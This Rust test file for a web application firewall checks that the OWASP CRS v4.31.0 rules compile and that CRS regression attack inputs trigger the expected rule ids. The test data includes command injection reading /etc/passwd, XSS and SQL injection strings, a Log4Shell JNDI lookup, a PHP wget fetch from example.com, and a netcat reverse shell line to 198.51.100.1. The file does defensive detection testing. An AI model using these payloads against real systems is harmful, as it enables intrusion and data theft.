//! The committed CRS v4.31.0 rule set: every file loads and compiles under the default limits,
//! and known CRS attacks (inputs from the CRS regression tests in `tests/regression/tests/`)
//! produce findings with the expected rule ids.

use std::collections::BTreeMap;

use fastwaf_core::{Finding, Findings};
use fastwaf_rules::crs::{CRS_V4_31_0, crs_v4_31_0_compile_limits, load_crs_v4_31_0};
use fastwaf_rules::{
    CompileLimits, CompiledRuleSet, LoadLimits, Pair, RequestFields, RuleFilter, ScanBudget,
    ScanState, builtin_detectors, load_rule_set_yaml,
};

fn compiled() -> CompiledRuleSet {
    let loaded = load_crs_v4_31_0().expect("load");
    assert!(loaded.diagnostics.is_empty(), "{:?}", loaded.diagnostics);
    let out = CompiledRuleSet::compile(
        &loaded.rule_set,
        &builtin_detectors(),
        &crs_v4_31_0_compile_limits(),
    )
    .expect("compile");
    assert!(out.diagnostics.is_empty(), "{:?}", out.diagnostics);
    assert_eq!(out.rule_set.len(), loaded.rule_set.rules.len());
    out.rule_set
}

fn eval(set: &CompiledRuleSet, pl: u8, fields: &RequestFields<'_>) -> Vec<Finding> {
    let sel = set.select(&RuleFilter::paranoia(pl, pl));
    let mut out = Findings::new();
    set.evaluate(
        &sel,
        fields,
        &mut ScanState::new(),
        &mut ScanBudget::from_cpu_budget_ms(50),
        &mut out,
    )
    .expect("evaluate");
    out.into_vec()
}

fn ids(f: &[Finding]) -> Vec<String> {
    f.iter().filter_map(|x| x.rule.clone()).collect()
}

#[test]
fn every_file_loads_and_compiles_under_default_limits() {
    let limits = crs_v4_31_0_compile_limits();
    assert_eq!(
        CompileLimits {
            backtrack_allow_list: None,
            ..limits.clone()
        },
        CompileLimits::default()
    );
    let mut total = 0;
    for (name, yaml) in CRS_V4_31_0 {
        let loaded = load_rule_set_yaml(yaml.as_bytes(), &LoadLimits::default())
            .unwrap_or_else(|e| panic!("{name}: {e:?}"));
        assert!(
            loaded.diagnostics.is_empty(),
            "{name}: {:?}",
            loaded.diagnostics
        );
        let out = CompiledRuleSet::compile(&loaded.rule_set, &builtin_detectors(), &limits)
            .unwrap_or_else(|e| panic!("{name}: {e:?}"));
        assert!(out.diagnostics.is_empty(), "{name}: {:?}", out.diagnostics);
        assert_eq!(out.rule_set.len(), loaded.rule_set.rules.len(), "{name}");
        total += out.rule_set.len();
    }
    let set = compiled();
    assert_eq!(set.len(), total);
    let mut per: BTreeMap<(String, u8), usize> = BTreeMap::new();
    for r in set.rules() {
        *per.entry((r.family.as_str().to_owned(), r.paranoia))
            .or_insert(0) += 1;
    }
    eprintln!(
        "CRS v4.31.0: {} rules, {} groups, {} bytes compiled",
        set.len(),
        set.group_count(),
        set.memory_usage()
    );
    for ((family, pl), n) in &per {
        eprintln!("  {family:<9} PL{pl}: {n}");
    }
    assert!(set.memory_usage() <= CompileLimits::default().max_compiled_bytes);
}

#[test]
fn backtracking_is_limited_to_listed_rules() {
    let loaded = load_crs_v4_31_0().unwrap();
    let limits = CompileLimits {
        backtrack_allow_list: Some(Default::default()),
        ..CompileLimits::default()
    };
    let out = CompiledRuleSet::compile(&loaded.rule_set, &builtin_detectors(), &limits).unwrap();
    let listed = fastwaf_rules::crs::crs_v4_31_0_backtrack_allow_list();
    assert_eq!(
        out.rule_set.len() + listed.len(),
        loaded.rule_set.rules.len()
    );
    assert!(
        listed.is_empty(),
        "4.31.0-fw.4 runs every CRS rule on the linear engines: {listed:?}"
    );
}

const CHAIN_RULES: [&str; 10] = [
    "932200", "932206", "932240", "932400", "933150", "941310", "942200", "942440", "944110",
    "944120",
];

#[test]
fn chained_matched_vars_rules_use_all_of_on_linear_engines() {
    let loaded = load_crs_v4_31_0().unwrap();
    for id in CHAIN_RULES {
        let r = loaded
            .rule_set
            .rules
            .iter()
            .find(|r| r.id == id)
            .unwrap_or_else(|| panic!("{id} missing"));
        assert_eq!(r.engine, fastwaf_ir::RegexEngine::Linear, "{id}");
        match (&r.r#match.op, id) {
            (fastwaf_ir::Operator::Rx(p), "941310") => assert!(!p.contains("(?="), "{p}"),
            (fastwaf_ir::Operator::AllOf(items), _) => assert!(items.len() >= 2, "{id}"),
            (op, _) => panic!("{id}: {op:?}"),
        }
    }
}

fn one(set: &CompiledRuleSet, pl: u8, fields: &RequestFields<'_>, id: &str) -> bool {
    ids(&eval(set, pl, fields)).iter().any(|i| i == id)
}

fn query_hit(set: &CompiledRuleSet, pl: u8, name: &[u8], value: &[u8], id: &str) -> bool {
    let q = [Pair::new(name, value)];
    one(
        set,
        pl,
        &RequestFields {
            query: &q,
            ..RequestFields::default()
        },
        id,
    )
}

#[test]
fn chained_matched_vars_rules_fire_on_crs_positives_only() {
    let set = compiled();
    let cases: &[(&str, u8, &[u8], bool)] = &[
        ("932200", 2, b"www.google.com;/bin/ca? /et*/passwd", true),
        ("932200", 2, b"www.google.com;cat /etc/${a}passwd", true),
        ("932200", 2, b"/bin/ca?/et*/passwd", false),
        ("932240", 2, b"garb=adduse[r];$garb pizza", true),
        (
            "932240",
            2,
            b"Schauen Sie sich diese Zahl an: 1'000'000",
            false,
        ),
        ("932400", 3, b"www.google.com;c$1at /etc$2/passwd", true),
        ("932400", 3, b"Total: $ 12 / 3 each", false),
        ("933150", 1, b"base64_decode()", true),
        ("933150", 1, b"bzdecomprEss()", true),
        ("933150", 1, b"base64_decode", false),
        (
            "941310",
            1,
            b"\xbcscript\xbealert(\xa2XSS\xa2)\xbc/script\xbe",
            true,
        ),
        ("941310", 1, b"\xbcscript\xbe benign", false),
        ("942440", 2, b"DROP sampletable;--", true),
        ("942440", 2, b"' or 1=1;\x00", true),
        ("942440", 2, b"my-slug--name", false),
        ("944110", 1, b"java.Runtime", true),
        ("944110", 1, b"java.ProcessBuilder", true),
        ("944110", 1, b"Runtime", false),
        ("944120", 1, b"ProcessBuilder.evil.clonetransformer", true),
        ("944120", 1, b"clonetransformer", false),
    ];
    for (id, pl, value, expected) in cases {
        assert_eq!(
            query_hit(&set, *pl, b"var", value, id),
            *expected,
            "{id} on {:?}",
            String::from_utf8_lossy(value)
        );
    }
    let referer = |v: &'static [u8]| {
        let h = [Pair::new(b"referer", v)];
        one(
            &set,
            2,
            &RequestFields {
                headers: &h,
                ..RequestFields::default()
            },
            "932206",
        )
    };
    assert!(referer(b"/bin/ca't' /et*/passwd"));
    assert!(!referer(b"http://www.example.com/page?param=test test"));
}

#[test]
fn chain_941310_is_redundant_on_short_inputs() {
    let y = |id: &str, rx: &str| {
        format!(
            "  - id: \"{id}\"\n    family: xss\n    severity: critical\n    targets: [query.values]\n    match: {{rx: {}}}\n",
            serde_json::to_string(rx).unwrap()
        )
    };
    let (_, head, chain) = fastwaf_crs::translate::REDUNDANT_CHAINS[0];
    let flags = fastwaf_crs::translate::RX_FLAGS;
    let doc = format!(
        "apiVersion: rules.fastwaf.franshub.io/v1\nkind: RuleSet\nmetadata: {{name: t, version: \"1\"}}\nrules:\n{}{}",
        y("head", &format!("{flags}{head}")),
        y("chain", &format!("{flags}{chain}"))
    );
    let loaded = load_rule_set_yaml(doc.as_bytes(), &LoadLimits::default()).unwrap();
    let set = CompiledRuleSet::compile(
        &loaded.rule_set,
        &builtin_detectors(),
        &CompileLimits::default(),
    )
    .unwrap()
    .rule_set;
    let alphabet: &[u8] = b"<>/ \x0b\xbc\xbea";
    let mut value: Vec<u8> = Vec::new();
    let mut chain_hits = 0;
    for len in 0..=5u32 {
        for n in 0..alphabet.len().pow(len) {
            value.clear();
            let mut k = n;
            for _ in 0..len {
                value.push(alphabet[k % alphabet.len()]);
                k /= alphabet.len();
            }
            let got = ids(&eval(
                &set,
                1,
                &RequestFields {
                    query: &[Pair::new(b"q", &value)],
                    ..RequestFields::default()
                },
            ));
            if got.iter().any(|i| i == "chain") {
                chain_hits += 1;
                assert!(
                    got.iter().any(|i| i == "head"),
                    "chain without head on {value:?}"
                );
            }
        }
    }
    assert!(chain_hits > 1000, "{chain_hits}");
}

#[test]
fn sqli_942100_libinjection() {
    let set = compiled();
    let q = [Pair::new(b"var", b"1234 OR 1=1")];
    let f = eval(
        &set,
        1,
        &RequestFields {
            query: &q,
            ..RequestFields::default()
        },
    );
    assert!(ids(&f).contains(&"942100".to_owned()), "{:?}", ids(&f));
    let body = [Pair::new(b"/var", b"-1839' or '1'='1")];
    let f = eval(
        &set,
        1,
        &RequestFields {
            body_free_text: &body,
            ..RequestFields::default()
        },
    );
    assert!(ids(&f).contains(&"942100".to_owned()), "{:?}", ids(&f));
}

#[test]
fn xss_941100_libinjection() {
    let set = compiled();
    let q = [Pair::new(
        b"input",
        b"<script xmlns=\"http://www.w3.org/1999/xhtml\">setTimeout(\"top.frame2.location=\"javascript:(function () {var x = document.createElement(\\\"script\\\");x.src = \\\"//example.com/popup.js?//\\\";document.childNodes\\[0\\].appendChild(x);}());\"\",1000)</script>",
    )];
    let f = eval(
        &set,
        1,
        &RequestFields {
            query: &q,
            ..RequestFields::default()
        },
    );
    assert!(ids(&f).contains(&"941100".to_owned()), "{:?}", ids(&f));
    let h = [Pair::new(
        b"user-agent",
        b"/char_test?mime=text/xml&body=%3Cx:script%20xmlns:x=%22http://www.w3.org/1999/xhtml%22%20src=%22data:,alert(1)%22%20/%3E",
    )];
    let f = eval(
        &set,
        1,
        &RequestFields {
            headers: &h,
            ..RequestFields::default()
        },
    );
    assert!(ids(&f).contains(&"941100".to_owned()), "{:?}", ids(&f));
}

#[test]
fn lfi_930100_path_traversal() {
    let set = compiled();
    let q = [Pair::new(b"foo", b".../.../WINDOWS/win.ini")];
    let f = eval(
        &set,
        1,
        &RequestFields {
            query: &q,
            ..RequestFields::default()
        },
    );
    assert!(ids(&f).contains(&"930100".to_owned()), "{:?}", ids(&f));
    let f = eval(
        &set,
        1,
        &RequestFields {
            uri_raw: Some(b"/get/%2e%2e%2f%2e%2e%2fetc/passwd?x=1"),
            ..RequestFields::default()
        },
    );
    assert!(ids(&f).contains(&"930100".to_owned()), "{:?}", ids(&f));
    let f = eval(
        &set,
        1,
        &RequestFields {
            path_raw: Some(b"/get/%2e%2e%2f%2e%2e%2fetc/passwd"),
            ..RequestFields::default()
        },
    );
    assert!(
        !ids(&f).contains(&"930100".to_owned()),
        "REQUEST_URI_RAW maps to uri.raw, not path.raw: {:?}",
        ids(&f)
    );
    let h = [Pair::new(
        b"referer",
        b"https://example.com/../../etc/passwd",
    )];
    let f = eval(
        &set,
        1,
        &RequestFields {
            headers: &h,
            ..RequestFields::default()
        },
    );
    assert!(
        !ids(&f).contains(&"930100".to_owned()),
        "Referer is excluded from 930100: {:?}",
        ids(&f)
    );
}

#[test]
fn rce_932160_and_scanner_913100_and_java_944150() {
    let set = compiled();
    let q = [Pair::new(b"932160-1", b"cat /etc/passwd")];
    let f = eval(
        &set,
        1,
        &RequestFields {
            query: &q,
            ..RequestFields::default()
        },
    );
    assert!(ids(&f).contains(&"932160".to_owned()), "{:?}", ids(&f));
    let h = [Pair::new(b"user-agent", b"Arachni/0.2.1")];
    let f = eval(
        &set,
        1,
        &RequestFields {
            headers: &h,
            ..RequestFields::default()
        },
    );
    assert!(ids(&f).contains(&"913100".to_owned()), "{:?}", ids(&f));
    let h = [Pair::new(
        b"user-agent",
        b"OWASP CRS test agent ${jndi:ldap://example.com/webshell}",
    )];
    let f = eval(
        &set,
        1,
        &RequestFields {
            headers: &h,
            ..RequestFields::default()
        },
    );
    assert!(ids(&f).contains(&"944150".to_owned()), "{:?}", ids(&f));
}

#[test]
fn php_933100_open_tag() {
    let set = compiled();
    let q = [Pair::new(
        b"foo",
        b"<? exec('wget http://example.com/r57.txt -O",
    )];
    let f = eval(
        &set,
        1,
        &RequestFields {
            query: &q,
            ..RequestFields::default()
        },
    );
    assert!(ids(&f).contains(&"933100".to_owned()), "{:?}", ids(&f));
}

#[test]
fn chained_matched_vars_942200_and_cookie_exclusions() {
    let set = compiled();
    let q = [Pair::new(b",varname\"", b"somedata")];
    let f = eval(
        &set,
        2,
        &RequestFields {
            query: &q,
            ..RequestFields::default()
        },
    );
    assert!(ids(&f).contains(&"942200".to_owned()), "{:?}", ids(&f));
    let q = [Pair::new(b"p", b",(41)")];
    let f = eval(
        &set,
        2,
        &RequestFields {
            query: &q,
            ..RequestFields::default()
        },
    );
    assert!(ids(&f).contains(&"942200".to_owned()), "{:?}", ids(&f));
    let benign = [Pair::new(b"p", b",0x41")];
    let f = eval(
        &set,
        2,
        &RequestFields {
            query: &benign,
            ..RequestFields::default()
        },
    );
    assert!(
        !ids(&f).contains(&"942200".to_owned()),
        "the chained !@rx guard must suppress 942200: {:?}",
        ids(&f)
    );

    let q = [Pair::new(b"mongoQ", b"[$lte]asdfsd")];
    let f = eval(
        &set,
        1,
        &RequestFields {
            query: &q,
            ..RequestFields::default()
        },
    );
    assert!(ids(&f).contains(&"942290".to_owned()), "{:?}", ids(&f));
    let c = [Pair::new(b"_ga_ABC123", b"[$lte]asdfsd")];
    let f = eval(
        &set,
        1,
        &RequestFields {
            cookies: &c,
            ..RequestFields::default()
        },
    );
    assert!(
        !ids(&f).contains(&"942290".to_owned()),
        "942290 excludes _ga cookies (REQUEST-999): {:?}",
        ids(&f)
    );
    let c = [Pair::new(b"session", b"[$lte]asdfsd")];
    let f = eval(
        &set,
        1,
        &RequestFields {
            cookies: &c,
            ..RequestFields::default()
        },
    );
    assert!(ids(&f).contains(&"942290".to_owned()), "{:?}", ids(&f));
}

#[test]
fn benign_request_is_clean_at_pl1() {
    let set = compiled();
    let q = [
        Pair::new(b"q", b"running shoes"),
        Pair::new(b"page", b"2"),
        Pair::new(b"email", b"user@example.com"),
    ];
    let h = [
        Pair::new(
            b"user-agent",
            b"Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0",
        ),
        Pair::new(b"accept", b"text/html,application/xhtml+xml"),
        Pair::new(b"host", b"www.example.com"),
    ];
    let f = eval(
        &set,
        1,
        &RequestFields {
            method: Some(b"GET"),
            path_raw: Some(b"/shop/search"),
            path_normalized: Some(b"/shop/search"),
            query: &q,
            headers: &h,
            client_ip: Some(b"198.51.100.7"),
            ..RequestFields::default()
        },
    );
    assert!(f.is_empty(), "{:?}", ids(&f));
}

#[test]
fn raw_query_931110_best_fit_942100_and_escape_sequences_932210() {
    let set = compiled();
    let raw = RequestFields {
        query_raw: Some(b"_CONF[path]=https://example.com/x"),
        ..RequestFields::default()
    };
    assert!(ids(&eval(&set, 1, &raw)).contains(&"931110".to_owned()));
    let decoded = [Pair::new(b"_CONF[path]", b"https://example.com/x")];
    let split = RequestFields {
        query: &decoded,
        ..RequestFields::default()
    };
    assert!(!ids(&eval(&set, 1, &split)).contains(&"931110".to_owned()));

    let q = [Pair::new(b"id", b"%u2019 OR 1=1-- -")];
    let f = eval(
        &set,
        1,
        &RequestFields {
            query: &q,
            ..RequestFields::default()
        },
    );
    assert!(ids(&f).contains(&"942100".to_owned()), "{:?}", ids(&f));

    let q = [Pair::new(
        b"foo",
        b";\\n.shell nc 198.51.100.1 6666 -e sh\\n",
    )];
    let f = eval(
        &set,
        2,
        &RequestFields {
            query: &q,
            ..RequestFields::default()
        },
    );
    assert!(ids(&f).contains(&"932210".to_owned()), "{:?}", ids(&f));
}

#[test]
fn large_fields_from_the_kind_repro_stay_inspected() {
    let set = compiled();
    let html: Vec<u8> = b"<p>Some <b>rich</b> text with a <a href=\"https://example.com/x\">link</a> and more words.</p>\n"
        .iter()
        .cycle()
        .take(60_000)
        .copied()
        .collect();
    let b64: Vec<u8> = (0..60_000usize)
        .map(|i| {
            b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
                [(i * 7919 + i / 3) % 64]
        })
        .collect();
    let words: Vec<u8> =
        b"the quick brown fox jumps over the lazy dog, select from where union and or not "
            .iter()
            .cycle()
            .take(60_000)
            .copied()
            .collect();
    for (label, full) in [
        ("aaaa", vec![b'a'; 60_000]),
        ("b64", b64),
        ("html", html),
        ("words", words),
    ] {
        for n in [1000usize, 1500, 6000, 60_000] {
            for pl in [1u8, 2, 4] {
                let body = [Pair::new(b"/pad", &full[..n])];
                let sel = set.select(&RuleFilter::paranoia(pl, pl));
                let mut state = ScanState::new();
                let r = set.evaluate(
                    &sel,
                    &RequestFields {
                        body_free_text: &body,
                        ..RequestFields::default()
                    },
                    &mut state,
                    &mut ScanBudget::unlimited(),
                    &mut Findings::new(),
                );
                assert_eq!(r, Ok(()), "{label} n={n} PL{pl}");
                assert!(
                    state.backtrack_limited().is_empty(),
                    "{label} n={n} PL{pl}: {:?}",
                    state.backtrack_limited()
                );
            }
        }
    }
}
